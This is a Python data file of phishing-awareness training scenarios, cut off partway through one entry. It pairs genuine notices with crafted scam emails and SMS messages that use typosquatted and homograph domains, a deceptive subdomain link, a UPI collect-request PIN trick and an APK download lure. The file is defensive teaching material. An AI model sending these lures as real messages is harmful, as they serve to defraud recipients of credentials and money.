"""
dataset.py - Authentic 60+ Scenario Bank for InboxZero: Real-World Threat Trainer
100% Offline, rich scenario dataset covering 3 Sections:
1. Inbox & Message Triage (Email, SMS & UPI)
2. Suspicious Chat Defender (DMs, WhatsApp, Slack & Support)
3. Files & App Permissions Check (Downloads, Attachments & OAuth Consent)

Each section contains 20+ scenarios divided into 3 Progressive Difficulty Tiers:
- Easy: Obvious red flags vs clearly safe messages
- Medium: Contextual pretexting vs legitimate urgent alerts
- Hard: Logically subtle & deceptive traps (homographs, SPF flaws, token extraction, over-scoped OAuth) vs real high-stakes edge cases
"""

from typing import List, Dict, Any

SCENARIOS: List[Dict[str, Any]] = [
    # =========================================================================
    # SECTION 1: INBOX & MESSAGE TRIAGE (EMAIL, SMS & UPI) - 21 SCENARIOS
    # =========================================================================

    # --- INBOX: EASY (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "INB_EASY_01",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["College Student", "Working Professional", "Everyday User / Senior"],
        "type": "Email",
        "title": "Amazon.in Order Delivery Confirmation",
        "sender_display": "Amazon.in Order Updates",
        "sender_raw": "auto-confirm@amazon.in",
        "reply_to": "auto-confirm@amazon.in",
        "subject": "Delivered: Your package containing 'Wireless Ergonomic Mouse'",
        "content": (
            "Hello,\n\n"
            "Your package was delivered today at 01:45 PM.\n\n"
            "Item: Logitech M575 Wireless Trackball Mouse\n"
            "Order #408-2910482-192810\n\n"
            "Track package or view your tax invoice in your account:\n"
            "https://www.amazon.in/your-orders\n\n"
            "Thank you for shopping with Amazon."
        ),
        "meta": {
            "url": "https://www.amazon.in/your-orders",
            "domain": "amazon.in",
            "security_status": "Valid EV SSL • SPF: PASS • DKIM: PASS",
            "highlight": "Legitimate e-commerce order confirmation from verified amazon.in domain"
        },
        "is_threat": False,
        "threat_type": "Legitimate Notification",
        "what_this_means": "This is an authentic delivery confirmation from Amazon India. It comes from the official '@amazon.in' domain, matches a real item, and contains no urgent demands or requests for passwords.",
        "clues_to_spot": [
            "Sender address ends with the authenticated domain '@amazon.in'",
            "Link directs to standard Amazon account portal (amazon.in/your-orders)",
            "Informational delivery note with zero panic, threats, or password prompts"
        ],
        "how_to_stay_safe": "Legitimate shipping updates never ask you to re-enter your payment credentials or download external tracking files.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_EASY_02",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["College Student", "Working Professional"],
        "type": "Email",
        "title": "PayPal Account Locked - Obvious Misspelled Domain",
        "sender_display": "PayPal Customer Protection Center",
        "sender_raw": "service-security@paypa1-support.com",
        "reply_to": "alert-desk992@gmail.com",
        "subject": "CRITICAL: Your PayPal Account Has Been Suspended Due to Fraud",
        "content": (
            "Dear Customer,\n\n"
            "We detected unauthorized login attempts from an unknown device in Russia. For your safety, "
            "your account is LOCKED. You must confirm your credit card and SSN/PAN within 24 hours or "
            "your account will be permanently closed.\n\n"
            "👉 Click here to unlock your funds: http://unlock-paypa1-account.com/verify\n\n"
            "PayPal Security Department"
        ),
        "meta": {
            "url": "http://unlock-paypa1-account.com/verify",
            "domain": "paypa1-support.com",
            "security_status": "Typosquatting Domain (numeral '1' instead of 'l') • Insecure HTTP",
            "highlight": "Obvious spelling alteration 'paypa1' instead of 'paypal'"
        },
        "is_threat": True,
        "threat_type": "Obvious Credential Phishing (Typosquatting)",
        "what_this_means": "This is a crude phishing attempt using a misspelled domain ('paypa1' with the number '1'). It uses generic 'Dear Customer' greetings and severe threats to scare you into submitting financial credentials.",
        "clues_to_spot": [
            "Lookalike domain uses numeral '1' instead of 'l' (paypa1-support.com)",
            "Generic salutation 'Dear Customer' instead of your real registered name",
            "Free generic Gmail address listed in the Reply-To field"
        ],
        "how_to_stay_safe": "Inspect company names in email addresses closely. Genuine companies never replace letters with numbers in their official domain names.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_EASY_03",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "SMS",
        "title": "Lottery Prize Win from Foreign Number",
        "sender_display": "+92-301-9921820",
        "sender_raw": "+92-301-9921820",
        "reply_to": "N/A",
        "subject": "SMS: You Won Rs. 50,00,000 Cash Prize!",
        "content": (
            "Congratulations! Your mobile number won 50 LAKHS in the International Mega Lucky Draw. "
            "To receive your prize in your bank, pay a small courier delivery processing fee of Rs. 2,000 "
            "to UPI ID: prizewinner-fund@ybl. Call Manager Ramesh immediately at 9821092812."
        ),
        "meta": {
            "url": "upi://pay?pa=prizewinner-fund@ybl",
            "domain": "SMS Gateway",
            "security_status": "Foreign Originating Number (+92) • Advance-Fee Fraud",
            "highlight": "Asking for an advance fee to receive an unearned lottery prize"
        },
        "is_threat": True,
        "threat_type": "Advance-Fee Lottery Scam",
        "what_this_means": "An obvious lottery advance-fee fraud. You cannot win a lottery you never entered, and real lotteries never demand an advance fee via UPI to release winnings.",
        "clues_to_spot": [
            "You cannot win a contest or lottery you never bought a ticket for",
            "Sent from an international number (+92) pretending to be a local draw",
            "Demands an upfront payment ('fee') to release your prize"
        ],
        "how_to_stay_safe": "Never pay money to claim a prize. Any notification asking for fees to release winnings is 100% fraudulent.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_EASY_04",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["College Student"],
        "type": "Email",
        "title": "Official Semester Exam Time Table Notification",
        "sender_display": "University Academic Registrar",
        "sender_raw": "exams@university-delhi.ac.in",
        "reply_to": "exams@university-delhi.ac.in",
        "subject": "Published: Final Schedule for Semester End-Term Examinations (Dec 2024)",
        "content": (
            "Dear Student,\n\n"
            "The final datesheet for the upcoming semester examinations has been published on the official campus portal. "
            "Please check your subject codes and exam dates accordingly.\n\n"
            "Official Portal: https://university-delhi.ac.in/academics/datesheet\n\n"
            "Examination Cell\nUniversity of Delhi"
        ),
        "meta": {
            "url": "https://university-delhi.ac.in/academics/datesheet",
            "domain": "university-delhi.ac.in",
            "security_status": "Valid SSL • Institutional .ac.in Domain • SPF: PASS",
            "highlight": "Legitimate institutional domain ending in .ac.in"
        },
        "is_threat": False,
        "threat_type": "Legitimate Academic Communication",
        "what_this_means": "A routine, authentic university exam schedule announcement. It uses the official .ac.in educational domain, links to the standard portal, and asks for no credentials.",
        "clues_to_spot": [
            "Sent from an authenticated university domain ending in '.ac.in'",
            "Informational notice with no threats, countdowns, or login traps",
            "Sender and Reply-To addresses match perfectly"
        ],
        "how_to_stay_safe": "University announcements linking directly to standard `.ac.in` portals without login demands are safe.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_EASY_05",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "Google Security Alert - Real 2FA Login You Initiated",
        "sender_display": "Google Accounts",
        "sender_raw": "no-reply@accounts.google.com",
        "reply_to": "no-reply@accounts.google.com",
        "subject": "Security alert: New sign-in on Windows",
        "content": (
            "Your Google Account was just signed in to from a new Windows device in New Delhi, India.\n\n"
            "Device: Chrome on Windows 11\nTime: Just now\n\n"
            "If this was you, you don't need to do anything. If you didn't sign in, check activity:\n"
            "https://myaccount.google.com/notifications\n\n"
            "Google Security Team"
        ),
        "meta": {
            "url": "https://myaccount.google.com/notifications",
            "domain": "google.com",
            "security_status": "Cryptographically signed by accounts.google.com • DKIM: PASS",
            "highlight": "Legitimate security alert matching user's own current login location and time"
        },
        "is_threat": False,
        "threat_type": "Legitimate Security Alert",
        "what_this_means": "An authentic security confirmation from Google triggered right after you logged in. It gives your exact device and city, and directs you to 'myaccount.google.com' without panicking.",
        "clues_to_spot": [
            "Official sender domain: no-reply@accounts.google.com",
            "Matches the action you just took (signing in from your current computer)",
            "Directs to the authentic Google settings portal (myaccount.google.com)"
        ],
        "how_to_stay_safe": "When you receive a security alert immediately after logging in from a new device, it is a normal confirmation. If you didn't log in, review account activity directly.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_EASY_06",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["Everyday User / Senior"],
        "type": "SMS",
        "title": "Electricity Disconnection Notice Tonight at 09:30 PM",
        "sender_display": "CP-DISCOM",
        "sender_raw": "+91-88219-01923",
        "reply_to": "N/A",
        "subject": "Power Cut Notice Tonight",
        "content": (
            "Dear Consumer, Your electricity will be DISCONNECTED tonight at 09:30 PM because last month bill "
            "Rs. 1,480 is not updated. Immediately call Electricity Officer Mr. Sharma at 8821901923 or "
            "install verification app: http://quicksupport-electricity-bill.apk.live"
        ),
        "meta": {
            "url": "http://quicksupport-electricity-bill.apk.live",
            "domain": "apk.live",
            "security_status": "Malicious Android APK • Unknown Personal Phone Number",
            "highlight": "Dangerous .apk file sent via SMS to steal banking OTPs"
        },
        "is_threat": True,
        "threat_type": "Malicious APK Utility Scam",
        "what_this_means": "A widespread utility fraud attempt. Scammers threaten an immediate power cut to induce panic, providing a personal phone number and a link to download a spyware .apk app.",
        "clues_to_spot": [
            "Link asks you to download an '.apk' installation package outside official app stores",
            "Provides a personal mobile number instead of an official utility customer care line",
            "Creates immediate panic with an arbitrary nighttime deadline"
        ],
        "how_to_stay_safe": "Never install .apk files sent via SMS. Check your physical electricity bill or pay only on your official state utility website.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_EASY_07",
        "category": "inbox",
        "difficulty": "Easy",
        "personas": ["Working Professional", "Everyday User / Senior"],
        "type": "Email",
        "title": "Netflix Account Suspension Threat - Generic Greeting",
        "sender_display": "Netflix Customer Service",
        "sender_raw": "billing-support@netflix-renew-service.org",
        "reply_to": "support@netflix-renew-service.org",
        "subject": "Important: Your Membership is on Hold (Update Payment)",
        "content": (
            "Hi Dear,\n\n"
            "We were unable to validate your billing details for the next billing cycle of your subscription. "
            "To prevent permanent termination of your streaming account, update your credit card details now:\n\n"
            "👉 https://netflix-update-card.billing-portal.org/login\n\n"
            "The Netflix Team"
        ),
        "meta": {
            "url": "https://netflix-update-card.billing-portal.org/login",
            "domain": "billing-portal.org",
            "security_status": "Third-Party Domain (.org) • Generic 'Hi Dear' Salutation",
            "highlight": "Unofficial domain mimicking Netflix"
        },
        "is_threat": True,
        "threat_type": "Subscription Credential Phishing",
        "what_this_means": "A classic subscription phishing email. The sender domain is an unofficial '.org' address, the greeting is 'Hi Dear' instead of your name, and the link steals credit card details.",
        "clues_to_spot": [
            "Root domain is 'billing-portal.org', NOT 'netflix.com'",
            "Unprofessional generic greeting: 'Hi Dear'",
            "Urgent threat of account termination over a regular subscription"
        ],
        "how_to_stay_safe": "To update any streaming subscription, never click email links. Open the official app or type netflix.com directly in your browser.",
        "recommended_action": "Report Threat"
    },

    # --- INBOX: MEDIUM (7 Scenarios: 4 Safe, 3 Threats) ---
    {
        "id": "INB_MED_01",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["College Student"],
        "type": "UPI Request",
        "title": "Scholarship Disbursement Disguised Collect Request",
        "sender_display": "National Scholarship Scheme (PFMS)",
        "sender_raw": "SMS Gateway: VK-NSPGOV",
        "reply_to": "VPA: nsp-grant-disburse@okaxis",
        "subject": "Scholarship Approved: Receive Rs. 25,000 Direct Credit",
        "content": (
            "National Scholarship Portal: Congrats! Your Merit Scholarship of Rs. 25,000 has been sanctioned. "
            "To receive the direct bank transfer, approve the authorization collect request on PhonePe/GPay:\n\n"
            "upi://pay?pa=nsp-grant-disburse@okaxis&pn=NSP_Scholarship&am=1.00&tn=GrantClaim_9821\n\n"
            "Note: Please enter your UPI PIN to authenticate deposit."
        ),
        "meta": {
            "url": "upi://pay?pa=nsp-grant-disburse@okaxis&pn=NSP_Scholarship&am=1.00",
            "domain": "UPI Collect Request",
            "security_status": "Personal VPA Handle (@okaxis) • Reversal Fraud",
            "highlight": "Entering UPI PIN ALWAYS debits your bank account, never credits it"
        },
        "is_threat": True,
        "threat_type": "UPI Collect Scam (Reversal Trick)",
        "what_this_means": "An insidious payment trick. The attacker sends a 'Collect' request disguised as receiving a grant. Entering your UPI PIN authorizes a withdrawal from your bank, stealing your money.",
        "clues_to_spot": [
            "The message claims you need to enter your UPI PIN to 'receive' or 'credit' money",
            "Uses a personal Axis Bank handle (@okaxis) pretending to be a government ministry",
            "Any transaction requiring your UPI PIN will DEBIT money from your account"
        ],
        "how_to_stay_safe": "Golden Rule of UPI: You NEVER need to enter your UPI PIN to receive money. UPI PIN is only needed to SEND money.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_MED_02",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "IT Helpdesk Password Expiry - Non-Clickable Instructions",
        "sender_display": "Enterprise IT Security Operations",
        "sender_raw": "infosec@enterprise-corp.com",
        "reply_to": "helpdesk@enterprise-corp.com",
        "subject": "Security Notice: Your Corporate Password Will Expire in 5 Days",
        "content": (
            "Hi Priya,\n\n"
            "As per the quarterly enterprise security policy, your corporate Windows/Okta password will expire in 5 days.\n\n"
            "For security reasons, we do NOT include clickable links in password notices. To change your password safely:\n"
            "1. Press Ctrl+Alt+Del on your corporate laptop and select 'Change a password', OR\n"
            "2. Navigate to your bookmarked intranet portal: https://login.enterprise-corp.com and go to Account Settings.\n\n"
            "Enterprise Information Security Desk"
        ),
        "meta": {
            "url": "None (No clickable links included by design)",
            "domain": "enterprise-corp.com",
            "security_status": "Corporate Exchange Server • SPF: PASS • DKIM: PASS",
            "highlight": "Legitimate enterprise security practice: providing non-clickable manual steps"
        },
        "is_threat": False,
        "threat_type": "Legitimate Security Best-Practice Notice",
        "what_this_means": "A model legitimate IT notice. Notice how it explicitly refuses to include clickable links, instructing you to use system hotkeys (Ctrl+Alt+Del) or your existing bookmarks to change your password.",
        "clues_to_spot": [
            "Explicitly contains NO clickable links to prevent credential harvesting",
            "Instructs user to use operating system native shortcuts (Ctrl+Alt+Del)",
            "Comes from the verified corporate email domain with full SPF/DKIM alignment"
        ],
        "how_to_stay_safe": "Legitimate corporate security teams often provide instructions without clickable links for sensitive actions like password changes.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_MED_03",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "HR Payroll Direct Deposit Update - Mismatched Reply-To",
        "sender_display": "Workday Payroll Alerts",
        "sender_raw": "payroll-notifications@workday.com",
        "reply_to": "payroll-internal-review@workday-payroll-support.net",
        "subject": "Action Required: Bank Account Reconciliation Hold for October Salary",
        "content": (
            "Dear Employee,\n\n"
            "Our automated compliance scanner flagged an unresolved routing discrepancy in your direct deposit profile. "
            "To avoid a 14-day hold on your salary disbursement, confirm your banking details on our portal:\n\n"
            "👉 https://workday.corp-payroll-portal.net/auth/login\n\n"
            "HR Operations Central"
        ),
        "meta": {
            "url": "https://workday.corp-payroll-portal.net/auth/login",
            "domain": "corp-payroll-portal.net",
            "security_status": "Mismatched Reply-To Domain • Domain Registered 3 Days Ago",
            "highlight": "Display address says workday.com but actual destination and Reply-To go to corp-payroll-portal.net"
        },
        "is_threat": True,
        "threat_type": "Payroll Phishing (Mismatched Reply-To & Subdomain)",
        "what_this_means": "A sophisticated payroll spear-phishing attack. The attacker spoofed the display address to say 'workday.com', but the Reply-To address and destination link actually point to 'corp-payroll-portal.net'.",
        "clues_to_spot": [
            "The destination link domain is 'corp-payroll-portal.net', not your company's real portal",
            "Reply-To address goes to an external suspicious domain ('workday-payroll-support.net')",
            "Urgent threat of holding your salary to force unverified compliance"
        ],
        "how_to_stay_safe": "Never click payroll or banking links in emails. Log in directly through your company's intranet or saved HR bookmarks.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_MED_04",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["Everyday User / Senior"],
        "type": "SMS",
        "title": "HDFC Bank Fraud Alert - Genuine No-Link SMS",
        "sender_display": "VM-HDFCBK",
        "sender_raw": "Shortcode: VM-HDFCBK",
        "reply_to": "N/A",
        "subject": "SMS: High-Value Transaction Alert",
        "content": (
            "Alert: Rs. 48,500.00 spent on your HDFC Bank Card ending 1829 at CROMA ELECTRONICS on 24-OCT at 14:10. "
            "If NOT done by you, call 1800-202-6161 immediately or lock your card in HDFC MobileBanking App. "
            "Never share your OTP with anyone."
        ),
        "meta": {
            "url": "None (Legitimate bank alert provides toll-free phone number, no link)",
            "domain": "hdfcbank.com",
            "security_status": "Verified Telecom Shortcode (VM-HDFCBK) • Genuine Helpline",
            "highlight": "Genuine bank security alert: contains NO clickable link and provides toll-free number"
        },
        "is_threat": False,
        "threat_type": "Legitimate Bank Fraud Alert",
        "what_this_means": "An authentic high-value transaction alert from HDFC Bank. Notice that it contains NO clickable link, gives the genuine published toll-free number (1800-202-6161), and reminds you never to share OTPs.",
        "clues_to_spot": [
            "Contains NO suspicious clickable web links",
            "Lists the official published toll-free bank customer care number",
            "Explicitly reinforces security hygiene: 'Never share your OTP with anyone'"
        ],
        "how_to_stay_safe": "Real bank transaction alerts inform you of charges without suspicious links, advising you to call official helpline numbers or use your mobile app.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_MED_05",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["Everyday User / Senior"],
        "type": "SMS",
        "title": "India Post Parcel Fee Trap - Tiny Rs. 28 Charge",
        "sender_display": "IN-POSTPKG",
        "sender_raw": "+91-94821-00213",
        "reply_to": "N/A",
        "subject": "SMS: Package Held at Sorting Hub",
        "content": (
            "India Post: Your package (ID #IN9821820) cannot be dispatched due to an incomplete street number. "
            "Please confirm your address and pay a nominal re-delivery fee of Rs. 28 within 24 hours to prevent "
            "package return: https://indiapost-parcels-track.top/address-update"
        ),
        "meta": {
            "url": "https://indiapost-parcels-track.top/address-update",
            "domain": "indiapost-parcels-track.top",
            "security_status": "Malicious TLD (.top) • Credit Card Sniffer",
            "highlight": "Tiny Rs. 28 fee is designed to bypass hesitation and steal full credit card details"
        },
        "is_threat": True,
        "threat_type": "Postal Smishing (Credit Card Sniffer)",
        "what_this_means": "A widespread delivery scam. The tiny fee (Rs. 28) is bait so you don't think twice. The fake website captures your full credit card number, expiry date, and CVV.",
        "clues_to_spot": [
            "Website ends in '.top', not the official government domain 'indiapost.gov.in'",
            "India Post never requests address updates or debit fees via random SMS links",
            "Small fee amount is psychological trick to lower your defenses"
        ],
        "how_to_stay_safe": "Track government postal deliveries only by entering tracking numbers on the official indiapost.gov.in website. Never enter payment details from an SMS.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_MED_06",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["College Student", "Working Professional"],
        "type": "Email",
        "title": "GitHub Security Advisory for Repository Dependency",
        "sender_display": "GitHub Dependabot",
        "sender_raw": "notifications@github.com",
        "reply_to": "noreply@github.com",
        "subject": "[Security Alert] High severity vulnerability found in lodash (repo: student-project)",
        "content": (
            "Hello,\n\n"
            "Dependabot detected 1 high severity vulnerability in a dependency of your repository student-project/web-app:\n\n"
            "Vulnerability: Prototype Pollution in lodash (CVE-2021-23337)\n"
            "Patched version: 4.17.21\n\n"
            "View vulnerability details and create automated pull request:\n"
            "https://github.com/student-project/web-app/security/dependabot/1\n\n"
            "The GitHub Team"
        ),
        "meta": {
            "url": "https://github.com/student-project/web-app/security/dependabot/1",
            "domain": "github.com",
            "security_status": "Valid GitHub EV SSL • Cryptographic Signature: github.com",
            "highlight": "Standard automated Dependabot vulnerability notice"
        },
        "is_threat": False,
        "threat_type": "Legitimate Developer Advisory",
        "what_this_means": "An authentic security advisory from GitHub Dependabot. It links directly to the authentic github.com repository security dashboard and contains standard CVE information.",
        "clues_to_spot": [
            "Authentic domain: github.com",
            "Relates to real open-source vulnerability tracking (CVE-2021-23337)",
            "Does not request credentials or direct you to third-party tools"
        ],
        "how_to_stay_safe": "Developer notifications from verified platforms like GitHub pointing directly to your own repositories are safe to review.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_MED_07",
        "category": "inbox",
        "difficulty": "Medium",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "Corporate Travel Desk Itinerary Confirmation",
        "sender_display": "American Express Global Business Travel",
        "sender_raw": "itinerary@amexgbt.com",
        "reply_to": "traveldesk@amexgbt.com",
        "subject": "E-Ticket & Travel Itinerary: Flight to Mumbai (Booking #AX9102)",
        "content": (
            "Dear Priya,\n\n"
            "Your flight booking for the upcoming regional conference has been confirmed by corporate procurement.\n\n"
            "Carrier: Air India AI-805 (DEL -> BOM)\n"
            "Departure: Nov 14, 07:15 AM\n\n"
            "View ticket details and seat assignments:\n"
            "https://travel.amexgbt.com/trips/view?pnr=AX9102\n\n"
            "Safe travels,\nAmex Global Business Travel"
        ),
        "meta": {
            "url": "https://travel.amexgbt.com/trips/view?pnr=AX9102",
            "domain": "amexgbt.com",
            "security_status": "Corporate Travel Vendor • SPF: PASS • DKIM: PASS",
            "highlight": "Authentic corporate travel management notification"
        },
        "is_threat": False,
        "threat_type": "Legitimate Corporate Travel Booking",
        "what_this_means": "A genuine business travel confirmation from an authenticated corporate travel vendor (amexgbt.com). Matches real booking structures with verified cryptographic sender signatures.",
        "clues_to_spot": [
            "Sender address matches official corporate travel vendor (amexgbt.com)",
            "Contains specific booking information without demanding immediate password entry",
            "Full cryptographic SPF and DKIM validation pass"
        ],
        "how_to_stay_safe": "Official corporate travel notices linking to the corporate booking portal with valid PNR records are safe.",
        "recommended_action": "Safe / Trust It"
    },

    # --- INBOX: HARD (7 Scenarios: 3 Safe, 4 Threats) ---
    {
        "id": "INB_HARD_01",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["Working Professional", "Everyday User / Senior"],
        "type": "Email",
        "title": "Google Security Checkup - Deceptive Subdomain Trap",
        "sender_display": "Google Accounts Security Alert",
        "sender_raw": "no-reply@accounts-google.com",
        "reply_to": "support@security-checkup.in",
        "subject": "Critical Security Notice: Suspicious Login Blocked on Your Account",
        "content": (
            "Google Identity Protection:\n\n"
            "Someone recently used your password to try to sign in to your Google Account from an unknown browser in Sofia, Bulgaria. "
            "We prevented the sign-in attempt. You must review your security activity now to secure your account:\n\n"
            "👉 https://accounts.google.com.security-checkup.in/auth/review?session=9821\n\n"
            "The Google Accounts Team"
        ),
        "meta": {
            "url": "https://accounts.google.com.security-checkup.in/auth/review?session=9821",
            "domain": "security-checkup.in",
            "security_status": "Deceptive Subdomain • Actual Root Domain is 'security-checkup.in'",
            "highlight": "Subdomain parsing flaw: attacker placed 'accounts.google.com' as subdomain of 'security-checkup.in'"
        },
        "is_threat": True,
        "threat_type": "Subdomain Deception Phishing (Reverse Proxy)",
        "what_this_means": "A deceptive subdomain attack. The link looks like Google because 'accounts.google.com' appears at the beginning, but the real root domain right before the first slash is 'security-checkup.in'.",
        "clues_to_spot": [
            "Root domain parsing: The website is 'security-checkup.in', NOT 'google.com'",
            "Reply-To address points to an external, third-party domain ('security-checkup.in')",
            "Deceptive visual similarity designed to fool users who only glance at the start of a URL"
        ],
        "how_to_stay_safe": "To find the real website, read the web address backward from the first single slash ('/') until you reach the domain name. The characters right before that slash tell you who owns the site.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_HARD_02",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "Microsoft 365 Shared Document - Homograph 'rn' for 'm'",
        "sender_display": "Microsoft OneDrive Team",
        "sender_raw": "sharepoint@rnicrosoft.com",
        "reply_to": "sharepoint@rnicrosoft.com",
        "subject": "Priya Nair shared 'Q4_Executive_Compensation_Review.docx' with you",
        "content": (
            "Priya Nair has invited you to edit 'Q4_Executive_Compensation_Review.docx' on Microsoft SharePoint.\n\n"
            "This link will work for 24 hours. Sign in with your corporate credentials to view:\n\n"
            "🔗 https://sharepoint.rnicrosoft.com/personal/pnair/documents/view\n\n"
            "Microsoft OneDrive & SharePoint Services"
        ),
        "meta": {
            "url": "https://sharepoint.rnicrosoft.com/personal/pnair/documents/view",
            "domain": "rnicrosoft.com",
            "security_status": "Visual Homograph Attack ('r' + 'n' mimicking 'm') • Credential Harvester",
            "highlight": "Homograph attack: 'rn' looks almost identical to 'm' in standard fonts"
        },
        "is_threat": True,
        "threat_type": "Homograph / Visual Typography Phishing",
        "what_this_means": "An insidious homoglyph attack. In standard fonts, the letters 'r' and 'n' next to each other ('rn') look virtually identical to the letter 'm'. The attacker registered 'rnicrosoft.com' instead of 'microsoft.com'.",
        "clues_to_spot": [
            "The domain is spelled with 'r' and 'n' ('rnicrosoft.com'), not an 'm'",
            "Uses sensitive confidential topic ('Executive Compensation') to tempt you into bypassing caution",
            "Steals corporate SSO login tokens via reverse proxy"
        ],
        "how_to_stay_safe": "Beware of lookalike letter combinations such as 'rn' for 'm', 'vv' for 'w', or 'cl' for 'd'. Use a password manager—it will never auto-fill credentials on mismatched domains.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_HARD_03",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["Everyday User / Senior", "Working Professional"],
        "type": "Email",
        "title": "HDFC Bank NetBanking Security Alert - SPF Alignment Failure",
        "sender_display": "HDFC Bank Security Desk",
        "sender_raw": "security@hdfcbank.com",
        "reply_to": "helpdesk@hdfc-verify.co.in",
        "subject": "Mandatory PAN Card Seeding Required for Internet Banking Access",
        "content": (
            "Dear Customer,\n\n"
            "In compliance with recent central regulatory guidelines, your internet banking access requires immediate "
            "PAN verification. Failure to seed PAN by midnight will trigger a debit freeze on your account.\n\n"
            "Update your PAN record securely: https://netbanking.hdfc-verify.co.in/entry\n\n"
            "HDFC Bank Ltd."
        ),
        "meta": {
            "url": "https://netbanking.hdfc-verify.co.in/entry",
            "domain": "hdfc-verify.co.in",
            "security_status": "SPF: FAIL • DKIM: NONE • Sender header spoofed from unauthorized server",
            "highlight": "Display address claims hdfcbank.com, but authentication fails and points to hdfc-verify.co.in"
        },
        "is_threat": True,
        "threat_type": "Spoofed Sender with SPF/DKIM Alignment Failure",
        "what_this_means": "A sophisticated spoofing attack. The display 'From' header appears as 'security@hdfcbank.com', but technical email headers reveal an SPF authentication failure and the link points to a fake domain ('hdfc-verify.co.in').",
        "clues_to_spot": [
            "Authentication check: SPF: FAIL and DKIM: NONE reveal the sender address is forged",
            "The web address destination is 'hdfc-verify.co.in', not the official 'hdfcbank.com'",
            "Coercive midnight deadline threatening debit freezes"
        ],
        "how_to_stay_safe": "Always check technical authentication and inspect the actual destination URL before trusting an email, even if the sender name looks legitimate.",
        "recommended_action": "Report Threat"
    },
    {
        "id": "INB_HARD_04",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["Working Professional"],
        "type": "Email",
        "title": "AWS Root Account MFA Device Removal Confirmation (Legitimate)",
        "sender_display": "Amazon Web Services",
        "sender_raw": "no-reply@signin.aws",
        "reply_to": "no-reply@signin.aws",
        "subject": "AWS Notification: MFA device deactivated for root user (Account 491028491029)",
        "content": (
            "Hello,\n\n"
            "A Multi-Factor Authentication (MFA) device was successfully removed from the root account of AWS Account ID 491028491029 "
            "on 24-OCT at 10:14 UTC.\n\n"
            "If you or an administrator made this change, no further action is required. If you did NOT authorize this change, "
            "an unauthorized party may have access to your account. Immediately contact AWS Support or open the AWS Console:\n"
            "https://console.aws.amazon.com/support/\n\n"
            "Amazon Web Services, Inc."
        ),
        "meta": {
            "url": "https://console.aws.amazon.com/support/",
            "domain": "aws.amazon.com",
            "security_status": "SPF: PASS • DKIM: PASS (signed by signin.aws) • Valid EV SSL",
            "highlight": "Legitimate urgent security advisory with verified cryptographic authentication"
        },
        "is_threat": False,
        "threat_type": "Legitimate High-Stakes Security Advisory (False-Positive Test)",
        "what_this_means": "An authentic high-priority security advisory from AWS. Notice that all cryptographic headers pass, the link points directly to 'console.aws.amazon.com', and it does not panic or ask you to reply with credentials.",
        "clues_to_spot": [
            "Full cryptographic SPF & DKIM pass signed by the genuine AWS gateway (signin.aws)",
            "Directs user to the authentic AWS Management Console URL (console.aws.amazon.com)",
            "Does not ask you to enter credentials on an unfamiliar third-party form"
        ],
        "how_to_stay_safe": "Don't falsely flag real critical security alerts. Check cryptographic headers (SPF/DKIM) and verify the destination domain matches the official service provider.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_HARD_05",
        "category": "inbox",
        "difficulty": "Hard",
        "personas": ["College Student"],
        "type": "Email",
        "title": "Google Cloud Student Credits Expiring - Legitimate Notice",
        "sender_display": "Google Cloud Training",
        "sender_raw": "googlecloud-noreply@google.com",
        "reply_to": "googlecloud-noreply@google.com",
        "subject": "Notice: Your $300 Google Cloud student promotional credits expire in 30 days",
        "content": (
            "Hi Rohit,\n\n"
            "This is a reminder that your allocated student promotional credits for Google Cloud Platform will expire in 30 days.\n\n"
            "You can review your remaining credit balance or check active compute instances directly in your Google Cloud Console:\n"
            "https://console.cloud.google.com/billing\n\n"
            "Thank you for building on Google Cloud.\nGoogle Cloud Education Team"
        ),
        "meta": {
            "url": "https://console.cloud.google.com/billing",
            "domain": "google.com",
            "security_status": "SPF: PASS • DKIM: PASS (google.com) • Strict DMARC Alignment",
            "highlight": "Legitimate student credit advisory with verified Google cryptographic alignment"
        },
        "is_threat": False,
        "threat_type": "Legitimate Academic Cloud Notice",
        "what_this_means": "A genuine reminder from Google Cloud Education. The email has a 30-day non-coercive timeline, passes strict DMARC alignment on google.com, and links directly to the official console.",
        "clues_to_spot": [
            "Official sender and strict cryptographic alignment (google.com)",
            "Reasonable 30-day reminder with no aggressive panic language",
            "Links directly to the authenticated Google Cloud Console (console.cloud.google.com)"
        ],
        "how_to_stay_safe": "Informational notifications about expiring promotional credits that link to official vendor subdomains with valid DKIM are legitimate.",
        "recommended_action": "Safe / Trust It"
    },
    {
        "id": "INB_HARD_06",
        "category": "inbox",
